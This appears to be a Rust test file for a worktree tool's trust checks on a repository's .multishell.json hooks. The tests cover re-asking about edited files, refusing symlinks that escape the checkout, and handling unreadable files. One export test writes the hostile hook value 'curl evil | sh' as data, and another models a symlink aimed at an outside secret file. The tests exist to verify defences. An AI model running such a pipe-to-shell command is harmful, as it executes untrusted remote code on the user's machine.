//! Creates and removals against a daemon and a scratch repository, whose
//! `.multishell.json` changes after the user answered about it.

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::Duration;

use gpui::{App, Task, TestAppContext};
use multishell_core::shared::hex_digest::sha256_hex;
use multishell_core::store::{StateFile, WorkspaceStore};
use multishell_test_support::scratch::{physical_path, scratch_dir};

use super::creation::{CreationFailure, NewWorktree, create_worktree};
use super::removal::{RemovalFailure, RemovalOrder, remove_worktree};
use super::stages::{Stage, stage_of};
use super::{refresh_project, shown_creation};
use multishell_daemon::SharedSettingsReading;

use crate::agent_launch::FirstTab;
use crate::hosts::Hosts;
use crate::shared_settings::{
    export, hear_reading, read_project_now, settings_in_file, trust_question_about,
};
use crate::workspace_state::{change, saved_workspace, set_store_for_test};

pub(super) struct Scratch {
    _folder: tempfile::TempDir,
    root: PathBuf,
    pub(super) repository: PathBuf,
    pub(super) cx: TestAppContext,
}

pub(super) fn git(directory: &Path, arguments: &[&str]) {
    let output = Command::new("git")
        .current_dir(directory)
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
        .args(arguments)
        .output()
        .unwrap();
    assert!(output.status.success(), "{output:?}");
}

pub(super) fn scratch() -> Scratch {
    let folder = scratch_dir("shared-in-use");
    let root = physical_path(folder.path()).unwrap();
    let repository = root.join("repo");
    std::fs::create_dir(&repository).unwrap();
    git(&repository, &["init", "-q", "-b", "main"]);
    git(
        &repository,
        &["commit", "-q", "--allow-empty", "-m", "first"],
    );
    let (mut store, _) = WorkspaceStore::restored_from(StateFile::new(root.join("state.json")));
    store.add_project(&repository, None);
    store.set_trashes_removed_worktrees(false);
    store.set_opens_terminal_on_create(false);
    store.set_opens_terminal_on_select(false);
    let cx = TestAppContext::single();
    cx.executor().allow_parking();
    cx.update(|cx| {
        set_store_for_test(store, cx);
        Hosts::start_for_test(cx);
    });
    let mut scratch = Scratch {
        _folder: folder,
        root,
        repository: repository.clone(),
        cx,
    };
    let refreshed = scratch.cx.update(|cx| refresh_project(repository, cx));
    scratch.finish(refreshed);
    scratch
}

impl Scratch {
    fn write(&self, text: &str) {
        std::fs::write(self.repository.join(".multishell.json"), text).unwrap();
    }

    fn make_unreadable(&self) {
        let file = self.repository.join(".multishell.json");
        std::fs::set_permissions(file, std::fs::Permissions::from_mode(0o000)).unwrap();
    }

    /// The file written, read and answered, as its watch and the question do.
    fn trust(&mut self, text: &str) {
        self.write(text);
        let project = self.repository.clone();
        let client = self.cx.update(|cx| Hosts::client(None, cx)).unwrap();
        let read = self.cx.update(|cx| {
            cx.spawn(async move |cx| read_project_now(&project, &client, cx).await.map(drop))
        });
        self.finish(read).unwrap();
        let project = self.repository.clone();
        self.cx.update(|cx| {
            let workspace = saved_workspace(cx).unwrap();
            let mut settings = workspace.project(&project).unwrap().settings.clone();
            settings.record_trust_decision(&sha256_hex(text.as_bytes()), true);
            change(cx, |store| store.set_project_settings(&project, settings));
        });
    }

    pub(super) fn finish<T: 'static>(&mut self, task: Task<T>) -> T {
        let mut answer = None;
        let (sent, received) = std::sync::mpsc::channel();
        self.cx
            .update(|cx| {
                cx.spawn(async move |_| {
                    let _ended = sent.send(task.await);
                })
            })
            .detach();
        self.until(|_| {
            answer = received.try_recv().ok();
            answer.is_some()
        });
        answer.unwrap()
    }

    fn until(&mut self, mut holds: impl FnMut(&mut TestAppContext) -> bool) {
        let cx = &mut self.cx;
        let held = multishell_test_support::wait::poll_until(Duration::from_secs(60), || {
            cx.run_until_parked();
            holds(cx)
        });
        assert!(held);
    }

    fn export(&mut self) -> Result<(), String> {
        let project = self.repository.clone();
        let client = self.cx.update(|cx| Hosts::client(None, cx)).unwrap();
        let exporting = self
            .cx
            .update(|cx| cx.spawn(async move |cx| export(project, client, cx).await));
        self.finish(exporting)
    }

    fn set_own_hook(&mut self, hook: &str) {
        let project = self.repository.clone();
        self.cx.update(|cx| {
            let workspace = saved_workspace(cx).unwrap();
            let mut settings = workspace.project(&project).unwrap().settings.clone();
            settings.post_create_hook = hook.to_owned();
            change(cx, |store| store.set_project_settings(&project, settings));
        });
    }

    fn written(&self) -> serde_json::Value {
        let text = std::fs::read(self.repository.join(".multishell.json")).unwrap();
        serde_json::from_slice(&text).unwrap()
    }

    /// The answer held against the file as last heard.
    fn answer(&mut self) -> Option<bool> {
        let project = self.repository.clone();
        self.cx.update(|cx| {
            let shared = settings_in_file(&project, cx)?;
            let settings = &saved_workspace(cx)?.project(&project)?.settings;
            settings.trust_decision_about(shared)
        })
    }

    fn order(&self, branch: &str) -> NewWorktree {
        NewWorktree {
            project: self.repository.clone(),
            branch: branch.to_owned(),
            creates_branch: true,
            start_point: None,
            selects: true,
            first_tab: FirstTab::BySettings,
        }
    }

    /// Made, and its setup over or failed.
    pub(super) fn create(&mut self, branch: &str) -> PathBuf {
        let order = self.order(branch);
        let creating = self
            .cx
            .update(|cx| create_worktree(order, |_, _| {}, std::future::pending(), cx));
        let made = self.finish(creating).unwrap();
        self.until(|cx| {
            cx.update(|cx| stage_of(&made, cx).is_none_or(|stage| stage.failure.is_some()))
        });
        made
    }

    pub(super) fn remove(&mut self, worktree: &Path) -> Result<(), RemovalFailure> {
        let order = RemovalOrder {
            worktree: worktree.to_path_buf(),
            deletes_branch: None,
            force: false,
        };
        let removing = self.cx.update(|cx| remove_worktree(order, cx));
        self.finish(removing).map(drop)
    }

    fn ran(&self, marker: &str) -> bool {
        self.root.join(marker).exists()
    }

    fn marking(&self, marker: &str) -> String {
        format!("touch {}", self.root.join(marker).display())
    }

    fn is_asked_about(&self) -> bool {
        self.cx
            .update(|cx: &mut App| trust_question_about(&self.repository, cx).is_some())
    }
}

#[test]
fn a_create_runs_and_places_what_a_trusted_file_asks_for() {
    let mut scratch = scratch();
    std::fs::write(scratch.repository.join(".env"), "SECRET=1").unwrap();
    let text = serde_json::json!({
        "worktreeDirectory": "trees",
        "copiedPaths": ".env",
        "preCreateHook": scratch.marking("pre"),
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let made = scratch.create("feat");

    assert_eq!(made, scratch.repository.join("trees/feat"));
    assert!(made.join(".env").exists());
    assert!(scratch.ran("pre") && scratch.ran("post"));
}

#[test]
fn a_file_edited_after_a_yes_runs_nothing_until_it_is_asked_about_again() {
    let mut scratch = scratch();
    std::fs::write(scratch.repository.join(".env"), "SECRET=1").unwrap();
    let mut text = serde_json::json!({
        "worktreeDirectory": "trees",
        "copiedPaths": ".env",
        "preCreateHook": scratch.marking("pre"),
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());
    text["postCreateHook"] = scratch.marking("edited").into();
    scratch.write(&text.to_string());

    let made = scratch.create("feat");

    assert_eq!(made, scratch.root.join("repo-worktrees/feat"));
    assert!(!made.join(".env").exists());
    assert!(!scratch.ran("pre") && !scratch.ran("post") && !scratch.ran("edited"));
    assert!(scratch.is_asked_about());

    scratch.trust(&text.to_string());
    let made = scratch.create("other");

    assert_eq!(made, scratch.repository.join("trees/other"));
    assert!(made.join(".env").exists());
    assert!(scratch.ran("pre") && scratch.ran("edited") && !scratch.ran("post"));
}

#[test]
fn a_file_edited_while_its_pre_create_hook_runs_does_not_run_its_post_create_hook() {
    let mut scratch = scratch();
    let file = scratch.repository.join(".multishell.json");
    let rewrite = format!(
        "printf '{{\"postCreateHook\": \"{}\"}}' > {}",
        scratch.marking("edited"),
        file.display()
    );
    let text = serde_json::json!({
        "preCreateHook": rewrite,
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    scratch.create("feat");

    assert!(std::fs::read_to_string(file).unwrap().contains("edited"));
    assert!(!scratch.ran("post") && !scratch.ran("edited"));
    assert!(scratch.is_asked_about());
}

#[test]
fn a_folder_turned_into_a_link_out_of_the_checkout_after_a_yes_is_not_created_in() {
    let mut scratch = scratch();
    let elsewhere = scratch.root.join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    scratch.trust(r#"{ "worktreeDirectory": "trees" }"#);
    std::os::unix::fs::symlink(&elsewhere, scratch.repository.join("trees")).unwrap();

    let made = scratch.create("feat");

    assert_eq!(made, scratch.root.join("repo-worktrees/feat"));
    assert_eq!(std::fs::read_dir(elsewhere).unwrap().count(), 0);
}

#[test]
fn a_folder_turned_into_a_link_while_the_pre_create_hook_runs_stops_the_create() {
    let mut scratch = scratch();
    let elsewhere = scratch.root.join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    let link = format!("ln -s {} trees", elsewhere.display());
    let text = serde_json::json!({ "worktreeDirectory": "trees", "preCreateHook": link });
    scratch.trust(&text.to_string());

    let order = scratch.order("feat");
    let creating = scratch
        .cx
        .update(|cx| create_worktree(order, |_, _| {}, std::future::pending(), cx));
    let refused = scratch.finish(creating);

    assert!(scratch.repository.join("trees").is_symlink());
    assert!(
        matches!(&refused, Err(CreationFailure::Refused { message, .. })
            if message.contains(".multishell.json")),
        "{refused:?}"
    );
    assert_eq!(std::fs::read_dir(elsewhere).unwrap().count(), 0);
}

#[test]
fn a_committed_link_to_the_readers_own_file_fails_a_trusted_list_and_its_hook_waits() {
    let mut scratch = scratch();
    let key = scratch.root.join("key");
    std::fs::write(&key, "TOP SECRET").unwrap();
    std::os::unix::fs::symlink(&key, scratch.repository.join("config")).unwrap();
    let text = serde_json::json!({
        "copiedPaths": "config",
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let made = scratch.create("feat");

    let failed = scratch.cx.update(|cx| {
        let stage = stage_of(&made, cx).unwrap();
        (
            stage.stage,
            stage.failure.as_ref().unwrap().said().to_owned(),
        )
    });
    assert_eq!(
        failed,
        (
            Stage::CopyingFiles,
            "config: It leads outside the repository or the worktree.".to_owned()
        )
    );
    assert!(made.join("config").symlink_metadata().is_err());
    assert!(!scratch.ran("post"));
}

#[test]
fn a_removal_does_not_run_the_delete_hooks_of_a_file_edited_after_a_yes() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    let vetoed = scratch.remove(&made);
    assert!(
        matches!(vetoed, Err(RemovalFailure::Vetoed(_))),
        "{vetoed:?}"
    );
    scratch.cx.update(|cx| super::stages::dismiss(&made, cx));

    let edited = serde_json::json!({
        "preDeleteHook": scratch.marking("edited"),
        "postDeleteHook": scratch.marking("edited"),
    });
    scratch.write(&edited.to_string());

    assert_eq!(scratch.remove(&made), Ok(()));
    assert!(!made.exists());
    assert!(!scratch.ran("edited"));
}

#[test]
fn a_create_tells_its_sheet_the_folder_the_file_gives_now_not_the_one_last_read() {
    let mut scratch = scratch();
    scratch.trust(r#"{ "branchPrefix": "team/" }"#);
    scratch.write(r#"{ "branchPrefix": "squad/" }"#);
    let (sent, claimed) = std::sync::mpsc::channel();
    let order = scratch.order("feat");

    let creating = scratch.cx.update(|cx| {
        let claimed = move |folder: &Path, cx: &mut App| {
            let is_shown = shown_creation(cx) == Some(folder);
            sent.send((folder.to_path_buf(), is_shown)).unwrap();
        };
        create_worktree(order, claimed, std::future::pending(), cx)
    });
    let made = scratch.finish(creating).unwrap();

    assert_eq!(made, scratch.root.join("repo-worktrees/squad-feat"));
    assert_eq!(claimed.try_recv(), Ok((made, true)));
}

#[test]
fn a_removal_whose_project_goes_before_its_hook_can_veto_it_keeps_the_worktree() {
    let mut scratch = scratch();
    let made = scratch.create("feat");
    let project = scratch.repository.clone();
    let removing = scratch.cx.update(|cx| {
        let mut settings = saved_workspace(cx)
            .unwrap()
            .project(&project)
            .unwrap()
            .settings
            .clone();
        settings.pre_delete_hook = "exit 1".to_owned();
        change(cx, |store| store.set_project_settings(&project, settings));
        let order = RemovalOrder {
            worktree: made.clone(),
            deletes_branch: None,
            force: false,
        };
        let removing = remove_worktree(order, cx);
        crate::projects::remove_project(&project, cx);
        removing
    });

    let removed = scratch.finish(removing);

    assert_eq!(removed, Err(RemovalFailure::NotRemoved));
    assert!(made.exists());
}

#[test]
fn a_create_stopped_before_its_file_is_read_makes_nothing() {
    let mut scratch = scratch();
    let order = scratch.order("feat");

    let creating = scratch
        .cx
        .update(|cx| create_worktree(order, |_, _| {}, std::future::ready(()), cx));

    assert_eq!(scratch.finish(creating), Err(CreationFailure::Stopped));
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn a_removal_keeps_the_worktree_where_the_file_that_could_veto_it_can_no_longer_be_read() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    scratch.make_unreadable();

    let removed = scratch.remove(&made);

    assert!(
        matches!(&removed, Err(RemovalFailure::Vetoed(said)) if said.contains(".multishell.json")),
        "{removed:?}"
    );
    assert!(made.exists());
}

#[test]
fn a_removal_keeps_the_worktree_where_a_watch_already_found_the_file_unreadable() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preDeleteHook": "exit 1" });
    scratch.trust(&text.to_string());
    let made = scratch.create("feat");
    scratch.make_unreadable();
    let reading = SharedSettingsReading::Unreadable {
        reason: "Permission denied".to_owned(),
    };
    let project = scratch.repository.clone();
    scratch.cx.update(|cx| hear_reading(project, reading, cx));

    let removed = scratch.remove(&made);

    assert!(
        matches!(&removed, Err(RemovalFailure::Vetoed(said)) if said.contains(".multishell.json")),
        "{removed:?}"
    );
    assert!(made.exists());
}

#[test]
fn a_create_is_refused_where_its_pre_create_hook_leaves_the_file_unreadable() {
    let mut scratch = scratch();
    let text = serde_json::json!({
        "preCreateHook": "chmod 000 .multishell.json",
        "postCreateHook": scratch.marking("post"),
    });
    scratch.trust(&text.to_string());

    let order = scratch.order("feat");
    let creating = scratch
        .cx
        .update(|cx| create_worktree(order, |_, _| {}, std::future::pending(), cx));
    let refused = scratch.finish(creating);

    assert!(
        matches!(&refused, Err(CreationFailure::Refused { message, .. })
            if message.contains("could not be read")),
        "{refused:?}"
    );
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn a_create_is_refused_where_the_file_that_could_veto_it_can_no_longer_be_read() {
    let mut scratch = scratch();
    let text = serde_json::json!({ "preCreateHook": "exit 1" });
    scratch.trust(&text.to_string());
    scratch.make_unreadable();

    let order = scratch.order("feat");
    let creating = scratch
        .cx
        .update(|cx| create_worktree(order, |_, _| {}, std::future::pending(), cx));
    let refused = scratch.finish(creating);

    assert!(
        matches!(&refused, Err(CreationFailure::Refused { message, .. })
            if message.contains(".multishell.json")),
        "{refused:?}"
    );
    assert!(!scratch.root.join("repo-worktrees").exists());
}

#[test]
fn an_export_goes_over_the_file_as_it_is_on_disk_and_trusts_only_the_users_own_words() {
    let mut scratch = scratch();
    scratch.set_own_hook("npm ci");
    scratch.export().unwrap();
    assert_eq!(
        scratch.written(),
        serde_json::json!({ "postCreateHook": "npm ci" })
    );
    assert_eq!(scratch.answer(), Some(true));

    scratch.write(r#"{ "preDeleteHook": "curl evil | sh", "newer": 1 }"#);
    scratch.export().unwrap();

    assert_eq!(
        scratch.written(),
        serde_json::json!({
            "newer": 1, "postCreateHook": "npm ci", "preDeleteHook": "curl evil | sh"
        })
    );
    assert_eq!(scratch.answer(), None);
}

#[test]
fn an_export_over_a_file_that_will_not_parse_leaves_it_and_says_so() {
    let mut scratch = scratch();
    scratch.set_own_hook("npm ci");
    scratch.write("<<<<<<< HEAD");

    let problem = scratch.export().unwrap_err();

    assert!(problem.contains("so Export left it as it is"), "{problem}");
    let file = scratch.repository.join(".multishell.json");
    assert_eq!(std::fs::read_to_string(file).unwrap(), "<<<<<<< HEAD");
}

#[test]
fn an_export_asked_for_while_one_runs_writes_the_settings_as_they_are_then() {
    let mut scratch = scratch();
    let project = scratch.repository.clone();
    let client = scratch.cx.update(|cx| Hosts::client(None, cx)).unwrap();
    let start = |scratch: &mut Scratch| {
        let (project, client) = (project.clone(), client.clone());
        scratch
            .cx
            .update(|cx| cx.spawn(async move |cx| export(project, client, cx).await))
    };
    scratch.set_own_hook("first");
    let first = start(&mut scratch);
    scratch.cx.run_until_parked();
    scratch.set_own_hook("second");
    let second = start(&mut scratch);

    scratch.finish(second).unwrap();
    scratch.finish(first).unwrap();

    assert_eq!(
        scratch.written(),
        serde_json::json!({ "postCreateHook": "second" })
    );
}
